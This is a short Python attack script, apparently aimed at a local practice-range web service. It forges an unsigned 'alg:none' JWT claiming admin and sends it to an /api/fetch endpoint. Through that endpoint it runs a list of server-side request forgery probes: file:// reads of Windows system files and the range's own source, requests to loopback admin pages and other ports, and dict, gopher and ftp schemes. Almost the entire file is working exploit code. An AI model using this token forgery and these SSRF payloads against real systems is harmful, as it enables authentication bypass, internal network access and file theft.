#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import base64, json, socket, urllib.error, urllib.request
OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))
def get(url, headers=None, timeout=8):
    req = urllib.request.Request(url, headers=headers or {})
    try:
        with OPENER.open(req, timeout=timeout) as r:
            return r.status, r.read(2048).decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read(2048).decode("utf-8", "replace")
    except Exception as e:
        return None, "%s: %s" % (type(e).__name__, e)
def b64(o):
    return base64.urlsafe_b64encode(json.dumps(o).encode()).rstrip(b"=").decode()
AUTH = {"Authorization": "Bearer " + b64({"alg":"none"}) + "." + b64({"sub":"admin"}) + "."}
B = "http://127.0.0.1:8890"
def f(target, timeout=8):
    import urllib.parse
    return get(B + "/api/fetch?url=" + urllib.parse.quote(target, safe=""), AUTH, timeout)

tests = [
    ("file read range source", "file:///D:/Artex/tools/range/range_server.py"),
    ("file read hosts", "file:///c:/windows/system32/drivers/etc/hosts"),
    ("file read win dir listing", "file:///c:/windows/win.ini"),
    ("internal admin via SSRF (no XFF)", "http://127.0.0.1:8890/admin"),
    ("loopback openapi", "http://127.0.0.1:8890/api/openapi.json"),
    ("other local svc 8891", "http://127.0.0.1:8891/"),
    ("other local svc 8080", "http://127.0.0.1:8080/"),
    ("dict scheme", "dict://127.0.0.1:8890/"),
    ("gopher scheme", "gopher://127.0.0.1:8890/_x"),
    ("ftp scheme", "ftp://127.0.0.1:21/"),
]
for name, t in tests:
    st, body = f(t)
    print("---", name, "->", st)
    print((body or "")[:260].replace("\n", "\\n"))
